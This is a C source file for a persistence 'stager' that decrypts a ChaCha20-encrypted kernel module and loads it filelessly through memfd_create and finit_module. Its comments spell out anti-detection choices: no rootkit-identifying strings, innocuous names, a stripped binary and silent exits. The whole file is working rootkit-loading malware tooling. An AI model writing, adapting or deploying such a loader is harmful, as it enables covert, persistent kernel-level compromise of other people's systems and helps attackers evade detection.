/* stager.c — generic boot-time module stager (persistence v3)
 *
 * Reads an encrypted blob, decrypts with ChaCha20, loads via memfd +
 * finit_module. Contains NO rootkit-identifiable strings: no "singularity",
 * no "rootkit", no "hook", no "hide". All paths are innocuous system-like
 * names. The binary is stripped at build time.
 *
 * Blob format (produced by chacha_tool enc):
 *   [32B key][12B nonce][chacha20 ciphertext = .ko]
 *
 * Build: gcc -Os -o stager stager.c chacha20.c && strip stager
 * Usage: stager <blob_path>   (silent on success, no output at all)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/syscall.h>

#ifndef __NR_finit_module
#define __NR_finit_module 313
#endif
#ifndef __NR_memfd_create
#define __NR_memfd_create 319
#endif

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

/* silent exit — no messages leak on failure either */
static void die(void) { _exit(1); }

int main(int argc, char **argv)
{
    if (argc < 2) die();

    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) die();

    off_t sz = lseek(fd, 0, SEEK_END);
    if (sz < 44) { close(fd); die(); }
    lseek(fd, 0, SEEK_SET);

    uint8_t *buf = malloc((size_t)sz);
    if (!buf) { close(fd); die(); }

    size_t off = 0;
    while (off < (size_t)sz) {
        ssize_t r = read(fd, buf + off, (size_t)sz - off);
        if (r <= 0) { free(buf); close(fd); die(); }
        off += (size_t)r;
    }
    close(fd);

    uint8_t *key = buf, *nonce = buf + 32, *ct = buf + 44;
    size_t ct_len = (size_t)sz - 44;

    chacha20_xor(ct, ct_len, key, nonce, 1);

    int mfd = (int)syscall(__NR_memfd_create, "cfg", 0);
    if (mfd < 0) { free(buf); die(); }

    off = 0;
    while (off < ct_len) {
        ssize_t w = write(mfd, ct + off, ct_len - off);
        if (w <= 0) { free(buf); close(mfd); die(); }
        off += (size_t)w;
    }
    free(buf);
    lseek(mfd, 0, SEEK_SET);

    syscall(__NR_finit_module, mfd, "", 0);
    close(mfd);
    return 0;
}
